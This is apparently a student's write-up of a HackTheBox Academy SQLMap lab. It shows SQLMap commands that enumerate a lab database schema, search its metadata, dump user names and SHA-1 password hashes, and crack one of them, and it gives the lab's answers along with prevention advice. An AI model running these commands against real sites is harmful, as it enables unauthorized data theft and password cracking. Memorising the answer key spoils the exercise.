# HTB Academy -- SQLMap Essentials

## Case #1: Column Search & User Password Recovery

![HTB
Academy](https://img.shields.io/badge/HTB-Academy-9FEF00?style=for-the-badge&logo=hackthebox&logoColor=black)
![SQLMap](https://img.shields.io/badge/Tool-SQLMap-blue?style=for-the-badge)
![Status](https://img.shields.io/badge/Status-Completed-success?style=for-the-badge)

## Overview

This document contains my practical notes for **Case #1** of the HTB
Academy SQLMap Essentials module.

The objective was to use SQLMap to inspect the lab database, search for
a column containing the word `style`, and identify the recovered
password associated with the user **Kimberly Wright**.

### Learning objectives

-   Identify a SQL injection point using SQLMap.
-   Understand database schema enumeration.
-   Search database metadata for column names.
-   Select a database, table, and specific columns.
-   Understand password hashes and dictionary-based recovery.
-   Interpret SQLMap output and warnings.

> **Lab environment:** HTB Academy -- SQLMap Essentials\
> **Case:** Case #1\
> **Target:** HTB Academy lab instance\
> **Tool:** SQLMap 1.10.12\
> **Operating system:** Kali Linux\
> **Backend DBMS:** MySQL / MariaDB

------------------------------------------------------------------------

# Case #1 -- Column Search and User Password Recovery

## 1. Understanding the scenario

The lab used a GET parameter named `id` as the SQL injection entry
point.

Target endpoint used in the terminal session:

``` text
http://154.57.164.66:39824/case1.php?id=1
```

Two questions had to be answered:

1.  What's the name of the column containing `style` in its name?
2.  What's the Kimberly user's password?

## 2. Initial database schema enumeration

### Initial attempt

The first command was entered without the required query parameter:

``` bash
sqlmap -u "154.57.164.66:39824" --schema
```

SQLMap returned:

``` text
[CRITICAL] no parameter(s) found for testing in the provided data
```

### Correct command

The target URL was corrected by including the `id` GET parameter:

``` bash
sqlmap -u "http://154.57.164.66:39824/case1.php?id=1" --schema
```

### Command explanation

  Option       Explanation
  ------------ ---------------------------------------------------
  `-u`         Specifies the target URL.
  `--schema`   Enumerates database schemas, tables, and columns.

### Result

SQLMap identified the backend DBMS as MySQL (MariaDB fork) and detected
the `id` parameter as injectable.

The output identified the following application database:

``` text
testdb
```

Relevant tables:

``` text
flag1
users
```

The `users` table contained these columns:

``` text
name
address
birthday
cc
email
id
occupation
password
phone
```

The `flag1` table contained:

``` text
content
id
```

## 3. Finding the column containing `style`

### SQLMap command

The following command was used to search for column names containing the
text `style`:

``` bash
sqlmap -u "http://154.57.164.66:39824/case1.php?id=1" --search -C style
```

### Option explanation

  -----------------------------------------------------------------------
  Option                              Explanation
  ----------------------------------- -----------------------------------
  `-u`                                Specifies the target URL.

  `--search`                          Searches database metadata for
                                      matching database objects.

  `-C style`                          Specifies the column-name search
                                      term.
  -----------------------------------------------------------------------

SQLMap prompted whether `style` should be treated as a LIKE pattern or
an exact column name. The default LIKE option was used.

### Result

SQLMap found a matching column in the system metadata database:

``` text
Database: information_schema
Table: ROUTINES

+-----------------+------------+
| Column          | Type       |
+-----------------+------------+
| PARAMETER_STYLE | varchar(8) |
+-----------------+------------+
```

### Answer -- Question 1

``` text
PARAMETER_STYLE
```

**Explanation:** The column name `PARAMETER_STYLE` contains the word
`STYLE`. It belongs to the `ROUTINES` table in the `information_schema`
database.

> **Observation:** SQLMap displayed a permission warning when attempting
> to retrieve entries from this metadata column. However, the column
> name itself was successfully identified.

## 4. Retrieving the user password hashes

After identifying the relevant database and table structure, the next
step was to retrieve the `name` and `password` columns from the `users`
table.

### SQLMap command

``` bash
sqlmap -u "http://154.57.164.66:39824/case1.php?id=1" \
-D testdb -T users -C name,password --dump
```

### Option explanation

  Option               Explanation
  -------------------- ----------------------------------------------
  `-u`                 Specifies the target URL.
  `-D testdb`          Selects the `testdb` database.
  `-T users`           Selects the `users` table.
  `-C name,password`   Selects the `name` and `password` columns.
  `--dump`             Retrieves records from the selected columns.

### SQLMap output

SQLMap recognized the values in the `password` column as possible
password hashes.

The terminal reported:

``` text
[INFO] recognized possible password hashes in column 'password'
```

It then asked whether the hashes should be processed using a
dictionary-based attack. The default dictionary was selected.

## 5. Understanding password hash recovery

A password hash is a one-way representation of a password. It is not
normally readable as the original plaintext password.

In this lab output, SQLMap identified the hash method as:

``` text
sha1_generic_passwd
```

The dictionary-based recovery process compared candidate passwords
against the stored hashes.

The terminal also showed that common password suffixes were enabled for
the recovery attempt.

### Relevant recovered result

The supplied terminal output contained the following entry:

``` text
Kimberly Wright
d642ff0feca378666a8727947482f1a4702deba0
(Enizoom1609)
```

This associates the recovered password with Kimberly Wright's stored
hash.

### Answer -- Question 2

``` text
Kimberly Wright's password: Enizoom1609
```

## 6. Complete commands -- Quick Reference

The following are the main commands used in this case:

### 1. Enumerate the database schema

``` bash
sqlmap -u "http://154.57.164.66:39824/case1.php?id=1" --schema
```

### 2. Search for a column containing `style`

``` bash
sqlmap -u "http://154.57.164.66:39824/case1.php?id=1" --search -C style
```

### 3. Retrieve the selected user columns

``` bash
sqlmap -u "http://154.57.164.66:39824/case1.php?id=1" \
-D testdb -T users -C name,password --dump
```

## 7. Important SQLMap options -- Quick Reference

  Option       Purpose
  ------------ ---------------------------------------------------
  `-u`         Specifies the target URL.
  `--schema`   Enumerates database schemas, tables, and columns.
  `--search`   Searches database metadata.
  `-C`         Specifies one or more columns.
  `-D`         Selects a database.
  `-T`         Selects a table.
  `--dump`     Retrieves selected database records.

------------------------------------------------------------------------

# Security Lessons and Prevention

This exercise demonstrates how SQL injection vulnerabilities can expose
database metadata and sensitive user information.

Developers should consider the following security measures:

### 1. Use parameterized queries

Prepared statements separate SQL instructions from user-supplied values.

Example using PHP PDO:

``` php
$stmt = $pdo->prepare(
    "SELECT * FROM users WHERE id = :id"
);

$stmt->execute([
    'id' => $id
]);
```

### 2. Protect stored passwords

Passwords should be stored using a dedicated password-hashing algorithm
such as Argon2id or bcrypt, with appropriate parameters and unique
salts.

Fast general-purpose hashes such as SHA-1 are not suitable for password
storage.

### 3. Apply least-privilege database permissions

The application's database account should only have the permissions
required for its normal operation.

### 4. Validate user input

Validate input according to its expected type and format. Use allowlists
for dynamic SQL identifiers such as column names.

### 5. Handle database errors securely

Avoid exposing SQL queries, database errors, or internal configuration
details to users.

------------------------------------------------------------------------

# What I Learned

Through this practical exercise, I improved my understanding of:

-   Using SQLMap to enumerate a database schema.
-   Identifying an injectable GET parameter.
-   Searching database metadata for column names.
-   Understanding the `information_schema` database.
-   Selecting specific databases, tables, and columns.
-   Retrieving user records and password hashes.
-   Understanding SHA-1 hash identification and dictionary-based
    recovery.
-   Interpreting SQLMap warnings and terminal output.
-   Recognizing the importance of secure password storage and
    parameterized queries.

## Final Answers

  -----------------------------------------------------------------------
  Question                            Answer
  ----------------------------------- -----------------------------------
  What's the name of the column       `PARAMETER_STYLE`
  containing `style` in its name?     

  What's the Kimberly user's          `Enizoom1609`
  password?                           
  -----------------------------------------------------------------------

## Conclusion

This case demonstrated how SQLMap can be used to identify SQL injection
vulnerabilities, inspect database structures, search column metadata,
and retrieve selected records.

It also highlighted the security risks of weak password-storage
practices and insufficient database permissions.

**Case #1 -- Completed.**

------------------------------------------------------------------------

*Disclaimer: These commands and results are documented for the
authorized HTB Academy lab environment. Only perform security testing
against systems for which you have explicit permission.*
